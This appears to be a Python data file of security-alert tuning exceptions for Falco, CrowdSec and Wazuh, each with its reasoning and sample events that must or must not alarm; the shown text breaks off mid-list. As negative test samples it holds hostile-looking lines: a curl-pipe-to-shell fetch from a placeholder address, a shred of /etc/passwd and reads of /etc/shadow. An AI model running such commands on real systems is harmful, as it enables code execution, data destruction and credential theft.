"""The starter lessons: every exception that keeps a normal build from raising an alarm, each with
its measured reason and the real lines that prove it.

This file is data. tune/build_seed.py turns it into db/seed_tuning.sql, and a test keeps the two
in step. Server names are roles: web, data, security. Addresses in sample lines come from the
documentation ranges (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24) and are never real.

A sample is {"kind": "ours" | "neighbor", "line": ..., "expect": {...}, "note": ...}.
  Wazuh   expect.via is "logtest" (default: a syslog or JSON line), "syscheck" (line is a JSON
          event) or "rootcheck" (line is the finding's text); neighbors name the rule and level
          they must still reach.
  Falco   line is a JSON object of the event's fields; ours must be matched by the lesson, a
          neighbor must not be.
  CrowdSec line is an nginx access-log line; ours is trusted, a neighbor is not.
"""
from __future__ import annotations

import json

OURS, NEIGHBOR = "ours", "neighbor"


def ours(line, rule=None, level=3, note="", **more):
    expect = {"quiet": True, "level": level, **more}
    if rule:
        expect["rule"] = str(rule)
    return {"kind": OURS, "line": line, "expect": expect, "note": note}


def neighbor(line, rule, level, note="", **more):
    return {"kind": NEIGHBOR, "line": line, "expect": {"rule": str(rule), "level": level, **more}, "note": note}


def syscheck(sid, agent, path, changed="", size_before=None):
    return json.dumps({"sid": sid, "agent": agent, "file": path, "changed_attributes": changed,
                       "size_before": size_before}, sort_keys=True)


def vault_line(policies, path, operation="read", error=None, kind="response", mount="kv", name="approle"):
    event = {"time": "2026-11-21T18:00:01.123456Z", "type": kind,
             "auth": {"client_token": "hmac-sha256:a1", "accessor": "hmac-sha256:b1", "display_name": name,
                      "policies": policies, "token_type": "service"},
             "request": {"id": "11111111-2222-3333-4444-555555555555", "operation": operation,
                         "mount_type": mount, "namespace": {"id": "root"}, "path": path},
             "response": {"mount_type": mount}}
    if error:
        event["error"] = error
    return json.dumps(event, separators=(",", ":"))


def web_get(path, status=200, method="GET", ip="198.51.100.7", agent="curl/8.5.0"):
    return f'{ip} - - [09/Dec/2026:10:00:00 +0000] "{method} {path} HTTP/1.1" {status} 0 "-" "{agent}"'


QUIET_DELIM = {"do": "quiet", "level": 3}

# --------------------------------------------------------------------------------------------
# Falco
# --------------------------------------------------------------------------------------------
WAZUH_DAEMONS = ["wazuh-agentd", "wazuh-execd", "wazuh-integratord", "wazuh-logcollector",
                 "wazuh-modulesd", "wazuh-syscheckd"]


def fe(**fields):
    return json.dumps(fields, sort_keys=True)


FALCO = [
    {
        "slug": "security-agent-reads-protected-files",
        "title": "The security agent's own daemons reading protected files is normal",
        "kind": "quiet",
        "match": {"rule": "Read sensitive file untrusted", "container": "host", "proc_in": WAZUH_DAEMONS},
        "action": {"do": "quiet"},
        "reason": ("Falco's stock rule accuses any program off its trusted list of reading the password and sudo "
                   "files. The file integrity monitor reads exactly those files, constantly, because hashing them "
                   "is its job, so the two halves of the detection stack accused each other and every accusation "
                   "became a phone push. Scoped to the host itself: a container cannot borrow it by naming its "
                   "process the same."),
        "seen_count": 420, "seen_period": "in 7.3 days on the data server (28 pushes in 15 minutes on the first day)",
        "samples": [
            ours(fe(**{"container.name": "host", "proc.name": "wazuh-syscheckd", "fd.name": "/etc/shadow"}),
                 note="The file integrity monitor hashing /etc/shadow."),
            neighbor(fe(**{"container.name": "web-app", "proc.name": "wazuh-syscheckd", "fd.name": "/etc/shadow"}),
                     "Read sensitive file untrusted", 0, note="A container naming its process the same still alarms.",
                     alarms=True),
            neighbor(fe(**{"container.name": "host", "proc.name": "cat", "fd.name": "/etc/shadow"}),
                     "Read sensitive file untrusted", 0, note="Any other program reading the file still alarms.",
                     alarms=True),
        ],
    },
    {
        "slug": "security-agent-container-reads-protected-files",
        "title": "The security agent's own container reading protected files is normal",
        "kind": "quiet",
        "match": {"rule": "Read sensitive file untrusted", "container": "aegis-wazuh-agent", "proc_in": WAZUH_DAEMONS},
        "action": {"do": "quiet"},
        "reason": ("The same accusation as on a host, in the one compose application: there the agent runs in the "
                   "container aegis-wazuh-agent, which the host lesson does not name, so the product's own agent "
                   "told a person each time it hashed the password file. Scoped to that container and those "
                   "daemons: any other program in it, and the same daemon's name in any other container, still alarm."),
        "seen_count": 46, "seen_period": "in 10 hours on one host, found by aegis report on 2026-12-20",
        "samples": [
            ours(fe(**{"container.name": "aegis-wazuh-agent", "proc.name": "wazuh-modulesd", "fd.name": "/etc/shadow"}),
                 note="The agent's configuration assessment reading /etc/shadow."),
            ours(fe(**{"container.name": "aegis-wazuh-agent", "proc.name": "wazuh-syscheckd", "fd.name": "/etc/shadow"}),
                 note="The file integrity monitor hashing /etc/shadow."),
            neighbor(fe(**{"container.name": "web-app", "proc.name": "wazuh-modulesd", "fd.name": "/etc/shadow"}),
                     "Read sensitive file untrusted", 0, note="A container naming its process the same still alarms.",
                     alarms=True),
            neighbor(fe(**{"container.name": "aegis-wazuh-agent", "proc.name": "cat", "fd.name": "/etc/shadow"}),
                     "Read sensitive file untrusted", 0, note="Any other program in the agent's container still alarms.",
                     alarms=True),
        ],
    },
    {
        "slug": "deploy-wipes-old-settings-file",
        "title": "Our deploy wiping its old settings file is normal",
        "kind": "quiet",
        "match": {"rule": "Remove Bulk Data from Disk", "container": "host", "proc": "shred", "parent": "bash",
                  "user": "root", "tty": False, "cwd": "/opt/aegisforge", "cmdline": "shred -n 1 -z -u .env"},
        "action": {"do": "quiet"},
        "reason": ("The deploy shreds the old .env before it writes the new one, so no secret stays on the disk. "
                   "Falco's stock rule fired once per deploy and each one was a phone push. The exception is the "
                   "exact program, parent, user, directory and command line with no terminal; a person at a "
                   "terminal, another file, other flags or any container still alarm."),
        "seen_count": 238, "seen_period": "in 15 days",
        "samples": [
            ours(fe(**{"container.name": "host", "proc.name": "shred", "proc.pname": "bash", "user.name": "root",
                       "proc.tty": 0, "proc.cwd": "/opt/aegisforge", "proc.cmdline": "shred -n 1 -z -u .env"}),
                 note="The deploy's own line."),
            neighbor(fe(**{"container.name": "host", "proc.name": "shred", "proc.pname": "bash", "user.name": "root",
                           "proc.tty": 34816, "proc.cwd": "/opt/aegisforge",
                           "proc.cmdline": "shred -n 1 -z -u .env"}),
                     "Remove Bulk Data from Disk", 0, note="The same command typed at a terminal.", alarms=True),
            neighbor(fe(**{"container.name": "host", "proc.name": "shred", "proc.pname": "bash", "user.name": "root",
                           "proc.tty": 0, "proc.cwd": "/opt/aegisforge",
                           "proc.cmdline": "shred -n 3 -z -u /etc/passwd"}),
                     "Remove Bulk Data from Disk", 0, note="Other flags and another file.", alarms=True),
        ],
    },
    {
        "slug": "postgres-health-check",
        "title": "The Postgres container's own health check reading the user files is normal",
        "kind": "quiet",
        "match": {"rule": "Read sensitive file untrusted", "container": "aegis-postgres", "proc": "pg_isready",
                  "parent": "sh"},
        "action": {"do": "quiet"},
        "reason": ("pg_isready, the health check, looks up its user in /etc/shadow every few seconds. Its parent is "
                   "the health check's own shell. The same program in any other container, or run by anything "
                   "else, still alarms."),
        "seen_count": 62004, "seen_period": "in 7.3 days on the data server",
        "samples": [
            ours(fe(**{"container.name": "aegis-postgres", "proc.name": "pg_isready", "proc.pname": "sh",
                       "fd.name": "/etc/shadow"}), note="The health check."),
            neighbor(fe(**{"container.name": "web-app", "proc.name": "pg_isready", "proc.pname": "sh",
                           "fd.name": "/etc/shadow"}),
                     "Read sensitive file untrusted", 0, note="Another container.", alarms=True),
            neighbor(fe(**{"container.name": "aegis-postgres", "proc.name": "cat", "proc.pname": "sh",
                           "fd.name": "/etc/shadow"}),
                     "Read sensitive file untrusted", 0, note="Another program in the same container.", alarms=True),
        ],
    },
    {
        "slug": "vault-health-check",
        "title": "The Vault container's own health check is normal",
        "kind": "quiet",
        "match": {"rule": "Drop and execute new binary in container", "container": "aegis-vault", "proc": "vault",
                  "parent": "sh", "cmdline_in": ["vault status", "vault -version"]},
        "action": {"do": "quiet"},
        "reason": ("`vault status` is the health check, and Falco counts a binary that the container's image "
                   "holds as new. Only those two command lines, run by the health check's shell, in this "
                   "container. A binary written and run in it, or any other command, still alarms."),
        "seen_count": 61734, "seen_period": "in 7.3 days on the data server",
        "samples": [
            ours(fe(**{"container.name": "aegis-vault", "proc.name": "vault", "proc.pname": "sh",
                       "proc.cmdline": "vault status"}), note="The health check."),
            neighbor(fe(**{"container.name": "aegis-vault", "proc.name": "vault", "proc.pname": "sh",
                           "proc.cmdline": "vault operator raft snapshot save /tmp/x"}),
                     "Drop and execute new binary in container", 0, note="Another command.", alarms=True),
            neighbor(fe(**{"container.name": "web-app", "proc.name": "vault", "proc.pname": "sh",
                           "proc.cmdline": "vault status"}),
                     "Drop and execute new binary in container", 0, note="Another container.", alarms=True),
        ],
    },
    {
        "slug": "postgres-archive-push-through-a-shell",
        "title": "Postgres archiving its write-ahead log through a shell is normal",
        "kind": "quiet",
        "match": {"rule": "Run shell untrusted", "container": "aegis-postgres", "parent": "postgres",
                  "cmdline_startswith": "sh -c -- pgbackrest --stanza=main archive-push"},
        "action": {"do": "quiet"},
        "reason": ("Postgres runs its archive command through `sh -c`, which the stock rule calls an untrusted "
                   "shell. Only a shell whose parent is Postgres and whose command line starts with the archive "
                   "push; any other shell in the container still alarms."),
        "seen_count": 2138, "seen_period": "in 7.3 days on the data server",
        "samples": [
            ours(fe(**{"container.name": "aegis-postgres", "proc.name": "sh", "proc.pname": "postgres",
                       "proc.cmdline": "sh -c -- pgbackrest --stanza=main archive-push pg_wal/0000000100000000000000A1"}),
                 note="Postgres archiving a segment."),
            neighbor(fe(**{"container.name": "aegis-postgres", "proc.name": "sh", "proc.pname": "postgres",
                           "proc.cmdline": "sh -c -- curl http://203.0.113.9/x | sh"}),
                     "Run shell untrusted", 0, note="A shell Postgres did not start for archiving.", alarms=True),
            neighbor(fe(**{"container.name": "aegis-postgres", "proc.name": "sh", "proc.pname": "bash",
                           "proc.cmdline": "sh -c -- pgbackrest --stanza=main archive-push x"}),
                     "Run shell untrusted", 0, note="The same words from another parent.", alarms=True),
        ],
    },
    {
        "slug": "container-runtime-setup-process",
        "title": "The container runtime setting up a container is normal",
        "kind": "quiet",
        "match": {"rule": "Drop and execute new binary in container",
                  "any_of": [{"proc_startswith": "runc"}, {"proc_numeric_init": True}]},
        "action": {"do": "quiet"},
        "reason": ("runc execs and writes inside a container's namespace for the first milliseconds. Its process is "
                   "named runc:[2:INIT] on some versions and by a number (\"6 init\") on a GitHub Actions runner. "
                   "The exception is by name only and is deliberately NOT narrowed by parent: on that runner a "
                   "`docker exec` shell also has runc as its parent, and a parent test would hide exactly the "
                   "shell the stock rules exist to catch. The first version did, and CI caught it."),
        "seen_count": None, "seen_period": "measured on Falco 0.45 and on a GitHub Actions runner, 2026-11-20",
        "samples": [
            ours(fe(**{"container.name": "web-app", "proc.name": "runc:[2:INIT]", "proc.pname": "runc",
                       "proc.cmdline": "runc:[2:INIT]"}), note="The runtime on a normal host."),
            ours(fe(**{"container.name": "web-app", "proc.name": "6", "proc.pname": "runc",
                       "proc.cmdline": "6 init"}), note="The runtime on a CI runner, named by a number."),
            neighbor(fe(**{"container.name": "web-app", "proc.name": "sh", "proc.pname": "runc",
                           "proc.cmdline": "sh"}),
                     "Drop and execute new binary in container", 0,
                     note="A docker exec shell on that runner has runc as its parent and must still alarm.",
                     alarms=True),
        ],
    },
    {
        "slug": "terminal-shell-in-container-is-critical",
        "title": "A terminal shell in any container is raised to CRITICAL",
        "kind": "level",
        "match": {"rule": "Terminal shell in container"},
        "action": {"do": "priority", "priority": "CRITICAL"},
        "reason": ("A shell in a container is an incident that should reach a person by push and email. Upstream "
                   "ships this rule at NOTICE, below the notifier's push floor, so it never paged at all and a "
                   "drill that counted Falco's own log passed anyway. Only the priority is replaced; the "
                   "condition stays upstream's, which needs an interactive terminal, so a scripted exec without "
                   "-t never trips it."),
        "seen_count": None, "seen_period": "",
        "samples": [],
    },
]

# --------------------------------------------------------------------------------------------
# CrowdSec
# --------------------------------------------------------------------------------------------
CROWDSEC = [
    {
        "slug": "bans-escalate-with-each-return",
        "title": "A ban lasts 4 hours, then 24 hours, then a week",
        "kind": "level",
        "match": {"scenario": "*", "scope": "Ip"},
        "action": {"do": "escalate", "durations": ["4h", "24h", "168h"]},
        "reason": ("Counting an address's decisions still in the engine's database (kept until the 7-day flush), a "
                   "scanner that comes back inside a week gets longer each time. Most bans are repeats of the same "
                   "addresses."),
        "seen_count": 681, "seen_period": "of 852 bans in 30 days were repeats of the same addresses",
        "samples": [],
    },
    {
        "slug": "decisions-go-to-wazuh-not-a-phone",
        "title": "Ban decisions are recorded in Wazuh, never pushed to a phone",
        "kind": "switch",
        "match": {"notifier": "wazuh_file"},
        "action": {"do": "enable"},
        "reason": ("A ban is work already done. Scanners hunting software we do not run made up most of the pushes, "
                   "every one already blocked. Each decision is one JSON line that Wazuh reads, so Wazuh decides "
                   "what is worth a page: only a surge or an SSH attack."),
        "seen_count": 197, "seen_period": "of 264 pushes in a week were bans",
        "samples": [],
    },
    {
        "slug": "health-check-paths-are-trusted",
        "title": "The health-check paths never earn a ban",
        "kind": "trust",
        "match": {"path_in": ["/healthz", "/nginx-health"], "path_prefix": "/healthz/"},
        "action": {"do": "trust"},
        "reason": ("Steady polling of the health endpoints, every few minutes from the uptime monitor, looks like a "
                   "crawler to the web server's log scenarios, so without this the monitor bans itself and then "
                   "reports the site down. The paths are read-only and cheap; an application-level refusal is the "
                   "proportionate answer, a network ban is not."),
        "seen_count": None, "seen_period": "",
        "samples": [
            ours(web_get("/healthz", 200, ip="203.0.113.10", agent="BetterUptime Bot"), trusted=True,
                 note="The monitor polling."),
            ours(web_get("/healthz/ready", 200, ip="203.0.113.10", agent="BetterUptime Bot"), trusted=True,
                 note="A path under the prefix."),
            neighbor(web_get("/healthz-admin/debug", 200), "crowdsecurity/http-probing", 0, trusted=False,
                     note="A path that only starts with the same letters."),
            neighbor(web_get("/.env", 404), "crowdsecurity/http-sensitive-files", 0, trusted=False,
                     note="A scanner hunting for settings files."),
        ],
    },
    {
        "slug": "uptime-monitor-login-probe-is-trusted",
        "title": "The uptime monitor's wrong-password login probe is trusted only from the monitor",
        "kind": "trust",
        "match": {"path": "/login", "method": "POST", "address_list": "betterstack-probes"},
        "action": {"do": "trust"},
        "reason": ("The login monitor posts a wrong password and expects a fast refusal, because only a real POST "
                   "shows that logins hang. To the web server's log scenarios a stream of failed logins is a brute "
                   "force by definition. It is exempt only from the monitor's published probe addresses, kept as a "
                   "managed list by name (the lesson never holds an address); from anywhere else a login brute "
                   "force is banned as before."),
        "seen_count": None, "seen_period": "",
        "samples": [
            ours(web_get("/login", 400, method="POST", ip="203.0.113.10", agent="BetterUptime Bot"), trusted=True,
                 lists={"betterstack-probes": ["203.0.113.10"]}, note="The probe, from a listed address."),
            neighbor(web_get("/login", 400, method="POST", ip="198.51.100.77"),
                     "crowdsecurity/http-generic-bf", 0, trusted=False,
                     lists={"betterstack-probes": ["203.0.113.10"]},
                     note="The same wrong-password POST from an address that is not on the list."),
            neighbor(web_get("/login", 400, method="GET", ip="203.0.113.10"),
                     "crowdsecurity/http-generic-bf", 0, trusted=False,
                     lists={"betterstack-probes": ["203.0.113.10"]},
                     note="A listed address, but not the probe's method."),
        ],
    },
    {
        "slug": "browser-security-reports-accepted-are-trusted",
        "title": "Browser security reports the application accepted never earn a ban",
        "kind": "trust",
        "match": {"path": "/csp-report", "method": "POST", "status": [204]},
        "action": {"do": "trust"},
        "reason": ("A security header makes every browser POST a report for each blocked resource, a dozen in one "
                   "page load, which looks like a crawl. A visitor must never be banned for what their browser "
                   "sends on its own. Only a report the application ACCEPTED (204) is exempt; a malformed (400) or "
                   "oversized (413) body is not, so abuse of the address is banned like any other."),
        "seen_count": None, "seen_period": "",
        "samples": [
            ours(web_get("/csp-report", 204, method="POST"), trusted=True, note="An accepted report."),
            neighbor(web_get("/csp-report", 400, method="POST"), "crowdsecurity/http-crawl-non-statics", 0,
                     trusted=False, note="A malformed body."),
            neighbor(web_get("/csp-report", 413, method="POST"), "crowdsecurity/http-crawl-non-statics", 0,
                     trusted=False, note="An oversized body."),
        ],
    },
    {
        "slug": "web-bans-apply-to-new-connections-only",
        "title": "Bans reach the website for new connections only",
        "kind": "switch",
        "match": {"ports": [80, 443], "connections": "new"},
        "action": {"do": "enable"},
        "reason": ("The firewall bouncer's bans sit in INPUT, which a Docker-published port never passes, so the "
                   "website was not protected at all. The web ban is one rule per ban set in DOCKER-USER: a NEW "
                   "connection from a banned address to port 80 or 443 is dropped. Never a reply to a connection "
                   "our own containers opened, and never traffic between containers."),
        "seen_count": 15539, "seen_period": "of 206,739 web requests in 14 days came from banned addresses",
        "samples": [],
    },
]

# --------------------------------------------------------------------------------------------
# Wazuh
# --------------------------------------------------------------------------------------------
SD_AGENT = "2026-12-06T08:00:11.467714+00:00"
DOCKER_LINES = [
    '2026-11-01T04:25:32.718060+00:00 web dockerd[1443]: time="2026-11-01T04:25:32.717943380Z" level=error '
    'msg="failed to validate image signature" error="resolving signature chain for image sha256:'
    'f70ad0adbb7e117f0fe42a63c553f28ea451edabc0148757b6efcd9735acaa20: expected image index descriptor, got '
    'application/vnd.docker.distribution.manifest.list.v2+json"',
    '2026-11-01T00:51:08.524946+00:00 web dockerd[1443]: time="2026-11-01T00:51:08.524081710Z" level=error '
    'msg="failed to close container stdin" container=1dd8dc5119f3307f14dbc97e04f66e8e03fdf2de26af3d85166fc72bb2905efc '
    'error="process does not exist af0b16598d146e7f4dd613ffe25daa567bcc379702524e8f2e2c33109493c18e: not found" '
    'module=libcontainerd namespace=moby',
    '2026-11-02T03:13:12.066636+00:00 web containerd[3406151]: time="2026-11-02T03:13:12.066571741Z" level=error '
    'msg="failed sending message on channel" error="write unix /run/containerd/containerd.sock.ttrpc->@: write: '
    'broken pipe"',
    '2026-11-07T01:48:41.800327+00:00 web containerd[3406151]: time="2026-11-07T01:48:41.798696655Z" level=error '
    'msg="(*service).Write failed" error="rpc error: code = Unavailable desc = ref moby/1/layer-sha256:'
    '6b37362b3da78869050b894b799ad4df04f1f3b52774087db0d81151570244c8 locked for 33.238155ms: unavailable"',
]
OOM = ("2026-11-17T21:09:47.467295+00:00 {host} kernel: {scope}: Killed process 3734716 ({proc}) "
       "total-vm:1520305924kB, anon-rss:437224kB, file-rss:2896kB, shmem-rss:209948kB, UID:0 pgtables:6848kB "
       "oom_score_adj:300")
APPARMOR = ('2026-11-01T06:34:57.236294+00:00 web kernel: audit: type=1400 audit(1793514897.235:1477): '
            'apparmor="DENIED" operation="capable" class="cap" profile="{profile}" pid=16160 comm="python3" '
            'capability=24  capname="sys_resource"')
FULL_CHANGE = "size,inode,mtime,md5,sha1,sha256"
DEPLOY_SENSITIVE = (r"^/opt/aegisforge/(?:\.(?:pg|vault|alert)certs/|\.pgbackrest_key|\.env|secrets\.enc|"
                    r"vault-bootstrap/|vault/|wazuh/etc/|docker-compose\.yml$|crowdsec/)|\.(?:key|crt|pem)$|"
                    r"^/etc/systemd/system")
ALLOWED_POLICIES = "worker-policy|housekeeping-policy|app-policy|default"
CRED_PATH = (r'"type":"response".*"path":"(?:secret/(?:data|metadata)/app/[^"/]+/credentials/[^"]*|'
             r'transit/decrypt/app-[^"]*)"')

WAZUH = [
    {
        "slug": "known-hosts-touched-by-backup",
        "title": "The nightly backup touching known_hosts, content unchanged, is normal",
        "kind": "quiet",
        "match": {"parent_rule": "550", "field": "file", "pattern": r"^/root/\.ssh/known_hosts$",
                  "changed": r"^mtime$", "server": "web"},
        "action": {"do": "quiet", "level": 3, "rule_id": 100995},
        "reason": ("The backup script touched known_hosts before every backup and paged at level 10 each night. The "
                   "script now touches it only when it is missing; this lesson is the net under it. A new line, a "
                   "changed owner or mode, or any content change adds a hash, uid or permission to the changed "
                   "attributes, fails the mtime-only test, and still pages at 10."),
        "seen_count": 11, "seen_period": "in 30 days",
        "samples": [
            ours(syscheck(550, "web", "/root/.ssh/known_hosts", "mtime"), rule=100995, via="syscheck",
                 note="mtime only."),
            neighbor(syscheck(550, "web", "/root/.ssh/known_hosts", "size,mtime,md5,sha1,sha256"), 100920, 10,
                     via="syscheck", note="Content changed."),
            neighbor(syscheck(550, "web", "/root/.ssh/authorized_keys", "mtime"), 100920, 10, via="syscheck",
                     note="A different file in the same folder."),
            neighbor(syscheck(550, "web", "/root/.ssh/known_hosts", "permission,mtime"), 100920, 10,
                     via="syscheck", note="Mode changed."),
            neighbor(syscheck(554, "web", "/etc/systemd/system/aegis-new.service"), 100920, 10, via="syscheck",
                     note="A unit added: how an intruder persists."),
            neighbor(syscheck(550, "data", "/root/.ssh/authorized_keys", "mtime"), 100910, 13, via="syscheck",
                     note="On the data server, SSH trust is a floor and trips the ladder."),
        ],
    },
    {
        "slug": "hotplug-exit-while-containers-are-recreated",
        "title": "cloud-init's hotplug handler exiting while our deploy recreates containers is normal",
        "kind": "quiet",
        "match": {"parent_rule": "40704", "match": "cloud-init-hotplugd.service: Main process exited"},
        "action": {"do": "quiet", "level": 3, "rule_id": 100996},
        "reason": ("Docker creates and removes network interfaces when a deploy recreates containers, each one "
                   "starts cloud-init's hotplug handler, and cloud-init rejects it. Every other unit that fails "
                   "(the backup service, a security agent) still alerts at 5."),
        "seen_count": 464, "seen_period": "in 30 days (442 of them this)",
        "samples": [
            ours("2026-12-06T00:06:52.911485+00:00 web systemd[1]: cloud-init-hotplugd.service: Main process "
                 "exited, code=exited, status=1/FAILURE", rule=100996),
            neighbor("2026-12-04T11:33:07.000000+00:00 web systemd[1]: aegis-backup.service: Main process exited, "
                     "code=exited, status=1/FAILURE", 40704, 5, note="The backup unit failing."),
            neighbor("2026-12-06T00:06:52.911485+00:00 web systemd[1]: wazuh-agent.service: Main process exited, "
                     "code=exited, status=1/FAILURE", 40704, 5, note="A security agent failing."),
        ],
    },
    {
        "slug": "log-rotation-truncates-our-logs",
        "title": "Our own log rotation truncating our own logs is normal",
        "kind": "quiet",
        "match": {"parent_rule": "592",
                  "text": r"File size reduced \(inode remained\): '/var/log/aegisforge/(?:falco|crowdsec|intake)\.(?:log|json)'"},
        "action": {"do": "quiet", "level": 3, "rule_id": 100997},
        "reason": ("Our own logrotate truncates these files every night. Only these paths. Any other log shrinking "
                   "(auth.log, syslog, a Wazuh log) is how an intruder hides, and still alerts at 8."),
        "seen_count": 75, "seen_period": "in 30 days",
        "samples": [
            ours("ossec: File size reduced (inode remained): '/var/log/aegisforge/falco.json'.", rule=100997),
            ours("ossec: File size reduced (inode remained): '/var/log/aegisforge/intake.log'.", rule=100997),
            neighbor("ossec: File size reduced (inode remained): '/var/log/auth.log'.", 592, 8,
                     note="auth.log shrinking is an intruder hiding."),
            neighbor("ossec: File size reduced (inode remained): '/var/log/aegisforge/other.json'.", 592, 8,
                     note="A log of ours with another name."),
            neighbor("ossec: File size reduced (inode remained): '/var/ossec/logs/ossec.log'.", 592, 8,
                     note="Wazuh's own log."),
        ],
    },
    {
        "slug": "manager-rebuilds-its-merged-file",
        "title": "The manager rebuilding its merged agent configuration is normal",
        "kind": "quiet",
        "match": {"parent_rule": "554", "field": "file", "pattern": r"^/var/ossec/etc/shared/default/merged\.mg$",
                  "server": "security"},
        "action": {"do": "quiet", "level": 3, "rule_id": 100998},
        "reason": ("The manager rebuilds its merged agent configuration whenever it restarts, and a deploy restarts "
                   "it when rules or config change. Only that one file, only on the manager."),
        "seen_count": None, "seen_period": "",
        "samples": [
            ours(syscheck(554, "security", "/var/ossec/etc/shared/default/merged.mg"), rule=100998, via="syscheck"),
            neighbor(syscheck(554, "security", "/var/ossec/etc/ossec.conf"), 554, 5, via="syscheck",
                     note="Another file added on the manager."),
        ],
    },
    {
        "slug": "client-keys-rewritten-from-empty",
        "title": "The manager rewriting client.keys from an empty file is normal",
        "kind": "quiet",
        "match": {"parent_rule": "550", "field": "file", "pattern": r"^/var/ossec/etc/client\.keys$",
                  "size_before": r"^0$", "server": "security"},
        "action": {"do": "quiet", "level": 3, "rule_id": 100999},
        "reason": ("On a restart the manager rewrites client.keys from an EMPTY file. Only a change whose old size "
                   "was 0 qualifies; a key added to or removed from a populated file is how a rogue agent "
                   "registers, and still alerts at 7."),
        "seen_count": 12, "seen_period": "in 30 days",
        "samples": [
            ours(syscheck(550, "security", "/var/ossec/etc/client.keys", "size,uid,user_name,inode,mtime,md5,sha1,sha256", "0"),
                 rule=100999, via="syscheck"),
            neighbor(syscheck(550, "security", "/var/ossec/etc/client.keys", "size,mtime,md5,sha1,sha256", "176"),
                     550, 7, via="syscheck", note="A key added to a populated file."),
        ],
    },
    {
        "slug": "ubuntu-pro-apparmor-denials",
        "title": "Ubuntu Pro's own apt jobs denied by AppArmor are normal",
        "kind": "quiet",
        "match": {"parent_rule": "52002", "text": r'profile="ubuntu_pro_(?:esm_cache|apt_news)"'},
        "action": {"do": "quiet", "level": 2, "rule_id": 101000},
        "reason": ("Ubuntu Pro's own apt jobs are denied a capability by AppArmor. The profile name is the match. A "
                   "denial for any other profile still alerts at 3."),
        "seen_count": 279, "seen_period": "in 30 days",
        "samples": [
            ours(APPARMOR.format(profile="ubuntu_pro_esm_cache"), rule=101000, level=2),
            ours(APPARMOR.format(profile="ubuntu_pro_apt_news"), rule=101000, level=2),
            neighbor(APPARMOR.format(profile="docker-default"), 52002, 3, note="Another profile denied."),
        ],
    },
    {
        "slug": "root-systemd-user-session-closed",
        "title": "Root's systemd user session closing is normal",
        "kind": "quiet",
        "match": {"parent_rule": "5502", "text": r"pam_unix\(systemd-user:session\): session closed for user root"},
        "action": {"do": "quiet", "level": 2, "rule_id": 101001},
        "reason": ("Root's systemd user session closes once per login. The OPENED line stays: it is the only login "
                   "record Wazuh keeps. A session closing on any other service (sshd, su, sudo) or for any other "
                   "user still alerts at 3."),
        "seen_count": 1490, "seen_period": "in 30 days",
        "samples": [
            ours(f"{SD_AGENT} data (sd-pam): pam_unix(systemd-user:session): session closed for user root",
                 rule=101001, level=2),
            neighbor(f"{SD_AGENT} data sshd[2210]: pam_unix(sshd:session): session closed for user root", 5502, 3,
                     note="An sshd session closed."),
            neighbor(f"{SD_AGENT} data (sd-pam): pam_unix(systemd-user:session): session closed for user ubuntu",
                     5502, 3, note="A user other than root."),
        ],
    },
    {
        "slug": "docker-pull-and-healthcheck-messages",
        "title": "Docker and containerd's pull and health-check error messages from our own deploys are normal",
        "kind": "quiet",
        "match": {"parent_rule": "86003",
                  "text": (r'msg="(?:failed to validate image signature|failed to close container stdin|'
                           r'failed sending message on channel|\(\*service\)\.Write failed)"')},
        "action": {"do": "quiet", "level": 2, "rule_id": 101002},
        "reason": ("Four messages come from our deploys' pulls and health checks. NOT the copy-stream-failed or "
                   "resolver lines: 1,234 and 248 of those came in a Docker incident on the data server, and a rule "
                   "that dropped them would have hidden it."),
        "seen_count": 394, "seen_period": "a month",
        "samples": [
            *[ours(line, rule=101002, level=2) for line in DOCKER_LINES],
            neighbor('2026-11-03T17:29:55.973552+00:00 web dockerd[1443]: time="2026-11-03T17:29:55.965626198Z" '
                     'level=error msg="copy stream failed" error="reading from a closed fifo" stream=stdout',
                     86003, 3, note="The copy stream failing, as in the incident."),
            neighbor('2026-11-01T20:57:30.829100+00:00 web dockerd[1443]: time="2026-11-01T20:57:30.828162432Z" '
                     'level=error msg="[resolver] failed to query external DNS server" client-addr="udp:127.0.0.1:53028" '
                     'dns-server="udp:127.0.0.53:53" error="read udp 127.0.0.1:53028->127.0.0.53:53: i/o timeout"',
                     86003, 3, note="The resolver failing, as in the incident."),
        ],
    },
    {
        "slug": "deploy-rewrote-a-file-with-identical-content",
        "title": "A deploy rewriting one of its own files with identical content is normal",
        "kind": "quiet",
        "match": {"parent_rule": "550", "field": "file", "pattern": r"^/opt/aegisforge|^/etc/systemd/system",
                  "changed": r"^(?:mtime|inode,mtime)$", "server": "data"},
        "action": {"do": "quiet", "level": 3, "rule_id": 101003, "order": 100},
        "reason": ("Deploy churn on the data server was 1,923 level-7 alerts, all inside 33 deploys. The deploy now "
                   "copies by checksum and writes a file only when its content differs; this is the net under it. "
                   "A content change adds size or the three hashes, a mode change adds permission: neither matches, "
                   "so only a rewrite with the same content is quieted."),
        "seen_count": 1923, "seen_period": "in 33 deploys",
        "samples": [
            ours(syscheck(550, "data", "/opt/aegisforge/.vaultcerts/server.crt", "mtime"), rule=101003, via="syscheck",
                 note="A certificate copied again, content identical."),
            ours(syscheck(550, "data", "/opt/aegisforge/.pgbackrest_key", "mtime"), rule=101003, via="syscheck"),
            ours(syscheck(550, "data", "/opt/aegisforge/app/app.py", "inode,mtime"), rule=101003, via="syscheck"),
            neighbor(syscheck(550, "data", "/opt/aegisforge/.vaultcerts/server.key", FULL_CHANGE), 101004, 7,
                     via="syscheck", note="A private key's CONTENT changed."),
            neighbor(syscheck(550, "data", "/opt/aegisforge/.pgcerts/server.crt", FULL_CHANGE), 101004, 7,
                     via="syscheck", note="A certificate's content changed."),
            neighbor(syscheck(550, "data", "/opt/aegisforge/.vaultcerts/server.key", "permission,mtime"), 101004, 7,
                     via="syscheck", note="A key's permissions opened."),
        ],
    },
    {
        "slug": "deploy-changed-a-sensitive-file",
        "title": "A content change to a key, certificate, secret, policy or unit still alerts at 7",
        "kind": "level",
        "match": {"parent_rule": ["550", "553", "554"], "field": "file", "pattern": DEPLOY_SENSITIVE,
                  "server": "data"},
        "action": {"do": "level", "level": 7, "rule_id": 101004, "order": 150},
        "reason": ("Keys, certificates, secrets, Vault policies, the compose file, Wazuh's own rules and the systemd "
                   "units are NOT quieted: a content change to any of them stays at 7. A new unit under "
                   "/etc/systemd/system is how an intruder persists. This rule sits between the rewrite rule and "
                   "the record-everything rule so it wins against the latter."),
        "seen_count": None, "seen_period": "",
        "samples": [
            neighbor(syscheck(553, "data", "/opt/aegisforge/vault-bootstrap/policies/app-policy.hcl"), 101004, 7,
                     via="syscheck", note="A Vault policy deleted."),
